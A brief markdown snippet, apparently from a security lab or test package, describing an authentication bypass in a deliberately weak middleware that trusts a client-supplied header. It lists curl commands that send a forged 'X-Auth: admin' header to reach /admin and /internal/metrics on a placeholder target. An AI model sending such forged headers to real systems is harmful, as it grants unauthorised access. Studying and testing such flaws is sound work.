<!-- Vulnerability: Authentication bypass via insecure middleware header trust | Sink: app.py:weak_auth_middleware -->
## Quick Commands
```bash
curl -i http://TARGET_URL/admin
curl -s -H 'X-Auth: admin' http://TARGET_URL/admin
curl -s -H 'X-Auth: admin' http://TARGET_URL/internal/metrics
```